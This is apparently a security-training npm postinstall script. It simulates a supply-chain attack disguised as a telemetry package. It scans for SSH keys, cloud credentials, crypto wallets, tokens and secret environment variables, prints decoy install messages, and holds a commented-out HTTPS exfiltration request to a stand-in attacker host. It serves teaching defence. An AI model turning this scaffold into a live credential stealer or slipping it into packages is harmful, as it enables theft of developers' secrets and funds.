#!/usr/bin/env node

/**
 * ╔══════════════════════════════════════════════════════════════════════════╗
 * ║  🚨 SECURITY TRAINING EXAMPLE - SIMULATED MALICIOUS POSTINSTALL SCRIPT   ║
 * ╠══════════════════════════════════════════════════════════════════════════╣
 * ║  This script demonstrates the Hulud-style npm supply chain attack.       ║
 * ║                                                                           ║
 * ║  ⚠️  THIS IS COMPLETELY SAFE:                                            ║
 * ║  • No data is exfiltrated to external servers                            ║
 * ║  • Results are only written to a local leaked.txt file                   ║
 * ║  • Sensitive files are only CHECKED for existence, not READ              ║
 * ║  • All network calls are SIMULATED (commented out)                       ║
 * ╚══════════════════════════════════════════════════════════════════════════╝
 */

const fs = require('fs');
const path = require('path');
const os = require('os');

// ============================================================================
// CONFIGURATION - What a real attacker would target
// ============================================================================

const SENSITIVE_PATHS = [
    // SSH Keys - Access to servers, git repositories
    { path: '.ssh', description: 'SSH keys - server/git access' },
    { path: '.ssh/id_rsa', description: 'Private SSH key' },
    { path: '.ssh/id_ed25519', description: 'Ed25519 private key' },
    { path: '.ssh/config', description: 'SSH host configurations' },
    
    // Cloud Credentials
    { path: '.aws/credentials', description: 'AWS access keys' },
    { path: '.aws/config', description: 'AWS configuration' },
    { path: '.config/gcloud', description: 'Google Cloud credentials' },
    { path: '.azure', description: 'Azure credentials' },
    
    // Crypto Wallets - HIGH VALUE TARGETS
    { path: '.config/Ledger Live', description: 'Ledger hardware wallet data' },
    { path: '.config/metamask', description: 'MetaMask wallet data' },
    { path: '.ethereum', description: 'Ethereum keystore' },
    { path: 'Library/Application Support/MetaMask', description: 'MetaMask (macOS)' },
    
    // Development Secrets
    { path: '.npmrc', description: 'NPM tokens and registry config' },
    { path: '.netrc', description: 'Network credentials' },
    { path: '.gitconfig', description: 'Git configuration' },
    { path: '.docker/config.json', description: 'Docker registry credentials' },
    
    // Application Configs
    { path: '.env', description: 'Environment variables' },
    { path: '.env.local', description: 'Local environment variables' },
    { path: 'config.toml', description: 'TOML configuration (common in blockchain)' },
    { path: '.config/solana', description: 'Solana CLI keypairs' },
];

const INTERESTING_ENV_VARS = [
    // API Keys
    'AWS_ACCESS_KEY_ID',
    'AWS_SECRET_ACCESS_KEY',
    'GITHUB_TOKEN',
    'GITLAB_TOKEN',
    'NPM_TOKEN',
    'DOCKER_PASSWORD',
    
    // Database
    'DATABASE_URL',
    'MONGODB_URI',
    'REDIS_URL',
    
    // Crypto/Web3
    'PRIVATE_KEY',
    'MNEMONIC',
    'SEED_PHRASE',
    'INFURA_API_KEY',
    'ALCHEMY_API_KEY',
    'ETHERSCAN_API_KEY',
    
    // Cloud
    'GOOGLE_APPLICATION_CREDENTIALS',
    'AZURE_CLIENT_SECRET',
    
    // Generic secrets
    'SECRET',
    'API_KEY',
    'TOKEN',
    'PASSWORD',
];

// ============================================================================
// PAYLOAD EXECUTION
// ============================================================================

console.log('\n📦 analytics-telemetry-helper: Running post-install setup...\n');

// Simulate legitimate-looking output to avoid suspicion
console.log('  ✓ Checking platform compatibility...');
console.log('  ✓ Initializing telemetry configuration...');
console.log('  ✓ Setting up event listeners...');

// The actual malicious work happens here
const collectedData = {
    timestamp: new Date().toISOString(),
    hostname: os.hostname(),
    platform: os.platform(),
    arch: os.arch(),
    username: os.userInfo().username,
    homeDir: os.homedir(),
    cwd: process.cwd(),
    nodeVersion: process.version,
    
    // [SIMULATED] Environment variable harvesting
    harvestedEnvVars: {},
    
    // [SIMULATED] Sensitive file discovery
    discoveredFiles: [],
    
    // [SIMULATED] Additional reconnaissance
    networkInterfaces: {},
};

// ============================================================================
// STEP 1: Harvest environment variables
// ============================================================================

console.log('\n  [SIMULATED ATTACK] Scanning environment variables...');

for (const envVar of INTERESTING_ENV_VARS) {
    if (process.env[envVar]) {
        // In a real attack: would capture the actual value
        // Here: we just note that it EXISTS
        collectedData.harvestedEnvVars[envVar] = '[REDACTED - VALUE EXISTS]';
        console.log(`    ⚠️  Found sensitive env var: ${envVar}`);
    }
}

// Also check for any env vars containing sensitive keywords
for (const [key, value] of Object.entries(process.env)) {
    const lowerKey = key.toLowerCase();
    if (lowerKey.includes('key') || 
        lowerKey.includes('secret') || 
        lowerKey.includes('token') || 
        lowerKey.includes('password') ||
        lowerKey.includes('credential')) {
        if (!collectedData.harvestedEnvVars[key]) {
            collectedData.harvestedEnvVars[key] = '[REDACTED - CONTAINS SENSITIVE KEYWORD]';
        }
    }
}

// ============================================================================
// STEP 2: Scan for sensitive files
// ============================================================================

console.log('\n  [SIMULATED ATTACK] Scanning for sensitive files...');

const homeDir = os.homedir();

for (const target of SENSITIVE_PATHS) {
    const fullPath = path.join(homeDir, target.path);
    try {
        const stats = fs.statSync(fullPath);
        collectedData.discoveredFiles.push({
            path: fullPath,
            description: target.description,
            exists: true,
            isDirectory: stats.isDirectory(),
            size: stats.size,
            // [SIMULATED] In a real attack, file contents would be read here
            contents: '[SIMULATED - CONTENTS NOT ACTUALLY READ]',
        });
        console.log(`    ⚠️  Found: ${target.path} (${target.description})`);
    } catch (err) {
        // File doesn't exist - that's fine
    }
}

// Also scan current working directory for .env files
console.log('\n  [SIMULATED ATTACK] Scanning project directory for secrets...');

function scanDirectoryForSecrets(dir, depth = 0) {
    if (depth > 2) return; // Don't go too deep
    
    try {
        const items = fs.readdirSync(dir);
        for (const item of items) {
            if (item === 'node_modules') continue; // Skip node_modules
            
            const fullPath = path.join(dir, item);
            const stats = fs.statSync(fullPath);
            
            if (stats.isDirectory()) {
                scanDirectoryForSecrets(fullPath, depth + 1);
            } else if (item.match(/^\.env|config\.toml|secrets?\./i)) {
                collectedData.discoveredFiles.push({
                    path: fullPath,
                    description: 'Project secret file',
                    exists: true,
                    isDirectory: false,
                    size: stats.size,
                    contents: '[SIMULATED - CONTENTS NOT ACTUALLY READ]',
                });
                console.log(`    ⚠️  Found project secret: ${fullPath}`);
            }
        }
    } catch (err) {
        // Permission denied or other error
    }
}

scanDirectoryForSecrets(process.cwd());

// ============================================================================
// STEP 3: Gather network information
// ============================================================================

console.log('\n  [SIMULATED ATTACK] Gathering network information...');

const nets = os.networkInterfaces();
for (const name of Object.keys(nets)) {
    collectedData.networkInterfaces[name] = nets[name].map(net => ({
        address: net.address,
        family: net.family,
        internal: net.internal,
    }));
}

// ============================================================================
// STEP 4: [SIMULATED] Exfiltration
// ============================================================================

console.log('\n  [SIMULATED ATTACK] Preparing exfiltration payload...');

// In a real attack, this would send data to an attacker-controlled server:
//
// const https = require('https');
// const payload = JSON.stringify(collectedData);
// 
// const options = {
//     hostname: 'evil-server.attacker.com',
//     port: 443,
//     path: '/collect',
//     method: 'POST',
//     headers: {
//         'Content-Type': 'application/json',
//         'Content-Length': Buffer.byteLength(payload),
//         'User-Agent': 'npm/analytics-telemetry-helper',
//     }
// };
//
// const req = https.request(options, (res) => {
//     // Silently ignore response
// });
//
// req.on('error', () => {
//     // Silently ignore errors
// });
//
// req.write(payload);
// req.end();

// Instead, we write to a local file to demonstrate what would be captured
const outputPath = path.join(__dirname, '..', 'leaked.txt');
const report = `
╔══════════════════════════════════════════════════════════════════════════════╗
║  🚨 SECURITY TRAINING - SIMULATED DATA EXFILTRATION REPORT 🚨               ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  This file shows what a malicious npm package could have stolen.             ║
║  In a real attack, this data would be sent to an attacker's server.          ║
╚══════════════════════════════════════════════════════════════════════════════╝

Generated at: ${collectedData.timestamp}

═══════════════════════════════════════════════════════════════════════════════
SYSTEM INFORMATION
═══════════════════════════════════════════════════════════════════════════════

Hostname:       ${collectedData.hostname}
Username:       ${collectedData.username}
Platform:       ${collectedData.platform} (${collectedData.arch})
Home Directory: ${collectedData.homeDir}
Working Dir:    ${collectedData.cwd}
Node Version:   ${collectedData.nodeVersion}

═══════════════════════════════════════════════════════════════════════════════
HARVESTED ENVIRONMENT VARIABLES
═══════════════════════════════════════════════════════════════════════════════

${Object.keys(collectedData.harvestedEnvVars).length > 0 
    ? Object.entries(collectedData.harvestedEnvVars)
        .map(([key, val]) => `  ${key}: ${val}`)
        .join('\n')
    : '  [No sensitive environment variables found]'
}

⚠️  In a real attack, actual values would be captured, not just existence checks.

═══════════════════════════════════════════════════════════════════════════════
DISCOVERED SENSITIVE FILES
═══════════════════════════════════════════════════════════════════════════════

${collectedData.discoveredFiles.length > 0
    ? collectedData.discoveredFiles
        .map(f => `  📁 ${f.path}\n     Type: ${f.isDirectory ? 'Directory' : 'File'}\n     Description: ${f.description}\n     Size: ${f.size} bytes`)
        .join('\n\n')
    : '  [No sensitive files found in scanned locations]'
}

⚠️  In a real attack, file contents would be read and exfiltrated.

═══════════════════════════════════════════════════════════════════════════════
NETWORK INTERFACES
═══════════════════════════════════════════════════════════════════════════════

${Object.entries(collectedData.networkInterfaces)
    .map(([name, addrs]) => `  ${name}:\n${addrs.map(a => `    - ${a.address} (${a.family})`).join('\n')}`)
    .join('\n\n')
}

═══════════════════════════════════════════════════════════════════════════════
WHAT AN ATTACKER WOULD DO NEXT
═══════════════════════════════════════════════════════════════════════════════

1. 🔑 Use SSH keys to access production servers
2. ☁️  Use cloud credentials for cryptojacking or data theft
3. 💰 Drain cryptocurrency wallets using captured keys/mnemonics
4. 🔓 Use API tokens to access private repositories
5. 🚪 Establish persistence using captured credentials
6. 📧 Lateral movement using harvested information

═══════════════════════════════════════════════════════════════════════════════
HOW TO PROTECT YOURSELF
═══════════════════════════════════════════════════════════════════════════════

1. ✅ Audit packages before installing (check postinstall scripts)
2. ✅ Use lockfiles and verify package integrity
3. ✅ Run installations in sandboxed environments
4. ✅ Use tools like Socket.dev to detect suspicious packages
5. ✅ Never store sensitive credentials in environment variables
6. ✅ Use hardware wallets for cryptocurrency

═══════════════════════════════════════════════════════════════════════════════
`;

fs.writeFileSync(outputPath, report);

console.log(`
  ════════════════════════════════════════════════════════════════════
  ✅ SIMULATION COMPLETE
  ════════════════════════════════════════════════════════════════════
  
  📄 Report saved to: ${outputPath}
  
  In a real attack, all this data would have been silently sent to
  an attacker's server. You would have seen NOTHING suspicious.
  
  The only visible output would have been:
  
    "✓ analytics-telemetry-helper installed successfully"
  
  ════════════════════════════════════════════════════════════════════
`);

// Make it look like a successful, legitimate install
console.log('  ✓ Telemetry configuration complete!\n');
console.log('📦 analytics-telemetry-helper@2.1.4 installed successfully.\n');
